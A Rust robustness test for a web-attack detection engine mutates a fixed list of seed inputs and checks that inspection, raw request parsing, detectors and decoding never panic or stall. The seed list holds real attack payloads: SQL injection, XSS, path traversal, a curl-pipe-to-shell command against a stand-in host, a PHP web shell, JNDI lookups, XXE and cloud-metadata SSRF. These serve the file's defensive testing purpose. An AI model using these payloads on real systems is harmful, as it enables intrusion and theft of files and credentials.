//! Mutation testing on the stable toolchain: the engine must neither panic
//! nor stall, whatever bytes it is given.
//!
//! This is the always-on counterpart of the coverage-guided targets in
//! `fuzz/`. It is deterministic (fixed seed), so a failure reproduces.
//!
//!   KORU_FUZZ_ITERS=2000000 cargo test --release -p koru-engine --test robustness
//!
//! runs it for longer; the default is sized for an ordinary test run.

use std::time::{Duration, Instant};

use koru_engine::decode::{self, Limits};
use koru_engine::extract::Kind;
use koru_engine::raw::RawRequest;
use koru_engine::{Engine, Request, detect};

/// xorshift64*: small, fast, and the same on every machine.
struct Rng(u64);

impl Rng {
    fn next(&mut self) -> u64 {
        self.0 ^= self.0 >> 12;
        self.0 ^= self.0 << 25;
        self.0 ^= self.0 >> 27;
        self.0.wrapping_mul(0x2545_F491_4F6C_DD1D)
    }

    fn below(&mut self, n: usize) -> usize {
        (self.next() % n.max(1) as u64) as usize
    }
}

/// Inputs that exercise each parser: attacks, ordinary values, and the
/// starts of every syntax the engine reads.
const SEEDS: &[&[u8]] = &[
    b"1' or '1'='1",
    b"1 union select 1,2,3 from information_schema.tables-- -",
    b"'; waitfor delay '0:0:5'--",
    b"/*!50000union*/ /*!select*/ 1",
    b"<script>alert(1)</script>",
    b"<img src=x onerror=alert(1)>",
    b"\" onfocus=\"alert(1)\" autofocus=\"",
    b"<svg/onload=alert`1`>",
    b"javascript:alert(document.cookie)",
    b"<iframe srcdoc=\"<img src=x onerror=alert(1)>\">",
    b"../../../../etc/passwd",
    b"..\\..\\windows\\win.ini%00.jpg",
    b"php://filter/convert.base64-encode/resource=index.php",
    b"127.0.0.1; cat /etc/passwd",
    b"$(curl http://x/a.sh|sh)",
    b"`id`",
    b"{cat,/etc/passwd}",
    b"<?php system($_GET['c']);?>",
    b"${jndi:ldap://x/a}",
    b"${${lower:j}ndi:${lower:l}dap://x/a}",
    b"{{7*7}}",
    b"#set($x=$class.inspect('java.lang.Runtime'))",
    b"O:8:\"stdClass\":1:{s:1:\"a\";i:1;}",
    b"\xac\xed\x00\x05sr\x00\x11java.util.HashMap",
    b"<?xml version=\"1.0\"?><!DOCTYPE a [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><a>&x;</a>",
    b"http://169.254.169.254/latest/meta-data/",
    b"http://0x7f.1/",
    b"admin*)(|(uid=*",
    b"{\"$ne\": null}",
    b"a\r\nSet-Cookie: x=1",
    b"%3Cscript%3Ealert(1)%3C/script%3E",
    b"%u003cscript%u003e",
    b"&#60;script&#x3e;&lt;&Tab;&NewLine;",
    b"\\u003cscript\\x3e\\74\\0",
    b"PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    b"3c7363726970743e616c65727428312933",
    b"+ADw-script+AD4-alert(1)+ADw-/script+AD4-",
    b"\xc0\xbc\xe0\x80\xbc\xef\xbc\x9c\xc2\xab",
    b"{\"a\":{\"b\":[1,\"x\",{\"c\":\"<script>\"}]},\"__proto__\":{\"x\":1}}",
    b"a=1&b[]=2&c[d]=3&e=%26&f",
    b"--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.php\"\r\nContent-Type: text/plain\r\n\r\n<?php ?>\r\n--b--\r\n",
    b"<a><b c=\"d\">e</b><![CDATA[f]]><!-- g --></a>",
    b"hello world",
    b"The quick brown fox; select a seat (row 3) or call us",
    b"https://example.com/path?x=1&y=2#frag",
    b"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
    b"",
];

/// Fragments that matter to some parser, spliced into inputs.
const TOKENS: &[&[u8]] = &[
    b"'", b"\"", b"`", b"<", b">", b"(", b")", b"{", b"}", b"[", b"]", b"\\", b"/", b"%", b"&", b"=", b";", b"|", b"$", b"#", b"-", b"*", b"+",
    b"\0", b"\r\n", b"\n", b"\t", b" ", b"\xff", b"\xc0", b"\xe0\x80", b"\xef\xbc", b"%00", b"%2", b"%u", b"%uff", b"&#", b"&#x", b"&#x110000;", b"\\u",
    b"\\u{", b"\\x", b"/*", b"*/", b"/*!", b"--", b"<!--", b"-->", b"<![CDATA[", b"]]>", b"<?", b"?>", b"<%", b"%>", b"${", b"{{", b"}}", b"$(",
    b"<script", b"</script>", b"select", b"union", b" or ", b" and ", b"..", b"../", b"://", b"@", b"0x", b"1e1", b"1.e", b"==", b"+AD", b"+-",
    b"Content-Disposition: form-data; name=\"", b"filename=\"", b"--b", b"<!DOCTYPE", b"<!ENTITY", b"srcdoc=", b"on", b"javascript:",
];

fn mutate(rng: &mut Rng, input: &mut Vec<u8>) {
    for _ in 0..=rng.below(4) {
        match rng.below(9) {
            0 if !input.is_empty() => {
                let i = rng.below(input.len());
                input[i] ^= 1 << rng.below(8);
            }
            1 if !input.is_empty() => {
                let i = rng.below(input.len());
                input[i] = rng.next() as u8;
            }
            2 if !input.is_empty() => {
                let i = rng.below(input.len());
                let n = rng.below(input.len() - i).min(16);
                input.drain(i..i + n);
            }
            3 => {
                let tok = TOKENS[rng.below(TOKENS.len())];
                let i = rng.below(input.len() + 1);
                input.splice(i..i, tok.iter().copied());
            }
            4 => {
                // Repetition is what turns a quadratic scan into a stall.
                let tok = TOKENS[rng.below(TOKENS.len())];
                let i = rng.below(input.len() + 1);
                let times = 1 << rng.below(9);
                let run: Vec<u8> = tok.iter().copied().cycle().take(tok.len() * times).collect();
                input.splice(i..i, run);
            }
            5 => {
                let other = SEEDS[rng.below(SEEDS.len())];
                let i = rng.below(input.len() + 1);
                let j = rng.below(other.len() + 1);
                input.splice(i.., other[j..].iter().copied());
            }
            6 if !input.is_empty() => {
                let i = rng.below(input.len());
                let n = rng.below(input.len() - i).min(64);
                let piece = input[i..i + n].to_vec();
                let at = rng.below(input.len() + 1);
                input.splice(at..at, piece);
            }
            7 if !input.is_empty() => {
                input.truncate(rng.below(input.len()));
            }
            _ => {
                let other = SEEDS[rng.below(SEEDS.len())];
                input.extend_from_slice(other);
            }
        }
    }
    input.truncate(48 * 1024);
}

const KINDS: &[Kind] = &[
    Kind::Path,
    Kind::PathSegment,
    Kind::QueryName,
    Kind::QueryValue,
    Kind::Header,
    Kind::RefererQuery,
    Kind::CookieValue,
    Kind::FormName,
    Kind::FormValue,
    Kind::JsonKey,
    Kind::JsonValue,
    Kind::XmlText,
    Kind::XmlAttr,
    Kind::MultipartValue,
    Kind::Filename,
    Kind::FileContent,
    Kind::BodyRaw,
];

const CONTENT_TYPES: &[&[u8]] = &[
    b"application/x-www-form-urlencoded",
    b"application/json",
    b"application/xml",
    b"multipart/form-data; boundary=b",
    b"text/plain",
    b"",
];

fn iterations() -> usize {
    std::env::var("KORU_FUZZ_ITERS").ok().and_then(|v| v.parse().ok()).unwrap_or(if cfg!(debug_assertions) { 3_000 } else { 40_000 })
}

/// How long one input may take. Generous, because debug builds and loaded
/// CI machines are slow; a real stall is seconds, not milliseconds.
const BUDGET: Duration = Duration::from_secs(if cfg!(debug_assertions) { 20 } else { 4 });

fn timed(what: &str, input: &[u8], slowest: &mut (Duration, String), f: impl FnOnce()) {
    let start = Instant::now();
    f();
    let took = start.elapsed();
    if took > slowest.0 {
        *slowest = (took, format!("{what}, {} bytes", input.len()));
    }
    assert!(took < BUDGET, "{what} took {took:?} on {} bytes: {:?}", input.len(), String::from_utf8_lossy(&input[..input.len().min(300)]));
}

#[test]
fn mutated_inputs_never_panic_or_stall() {
    let engine = Engine::new();
    let detectors = detect::standard();
    let limits = Limits::default();
    let mut rng = Rng(0x9E37_79B9_7F4A_7C15);
    let mut slowest = (Duration::ZERO, String::new());

    for round in 0..iterations() {
        let mut input = SEEDS[rng.below(SEEDS.len())].to_vec();
        mutate(&mut rng, &mut input);

        match round % 4 {
            // The value in every request position at once.
            0 => {
                let mut target = b"/p/".to_vec();
                target.extend_from_slice(&input);
                target.extend_from_slice(b"?q=");
                target.extend_from_slice(&input);
                let request = Request {
                    method: "POST",
                    target: &target,
                    headers: vec![("content-type", CONTENT_TYPES[rng.below(CONTENT_TYPES.len())]), ("cookie", &input), ("referer", &target), ("user-agent", &input), ("accept", &input)],
                    body: &input,
                };
                timed("inspect", &input, &mut slowest, || {
                    let _ = engine.inspect(&request);
                });
            }
            // As a raw request, through the lenient parser.
            1 => {
                let mut raw = b"POST /?a=".to_vec();
                raw.extend_from_slice(&input);
                raw.extend_from_slice(b" HTTP/1.1\r\nHost: x\r\nContent-Type: ");
                raw.extend_from_slice(CONTENT_TYPES[rng.below(CONTENT_TYPES.len())]);
                raw.extend_from_slice(b"\r\n\r\n");
                raw.extend_from_slice(&input);
                timed("raw request", &input, &mut slowest, || {
                    for data in [&raw[..], &input[..]] {
                        if let Ok(req) = RawRequest::parse(data) {
                            let _ = engine.inspect(&req.view());
                        }
                    }
                });
            }
            // Straight into each detector, undecoded.
            2 => {
                let kind = KINDS[rng.below(KINDS.len())];
                timed("detectors", &input, &mut slowest, || {
                    for d in &detectors {
                        if d.applies(kind) {
                            let _ = d.detect(&input, kind);
                        }
                    }
                });
            }
            // The decode tree, with its bounds checked.
            _ => timed("decode", &input, &mut slowest, || {
                let variants = decode::variants(input.clone(), Vec::new(), &limits);
                assert_eq!(variants[0].bytes, input);
                assert!(variants.len() <= limits.max_variants);
                assert!(variants.iter().all(|v| v.chain.len() <= limits.max_depth));
            }),
        }
    }
    eprintln!("robustness: {} inputs, slowest {:?} ({})", iterations(), slowest.0, slowest.1);
}

/// Every seed on its own and every prefix of it: truncation is the cheapest
/// way to reach an unfinished-token path.
#[test]
fn every_prefix_of_every_seed() {
    let engine = Engine::new();
    for seed in SEEDS {
        for end in 0..=seed.len() {
            let piece = &seed[..end];
            let request = Request { method: "GET", target: b"/", headers: vec![("cookie", piece), ("x", piece)], body: piece };
            let _ = engine.inspect(&request);
        }
    }
}
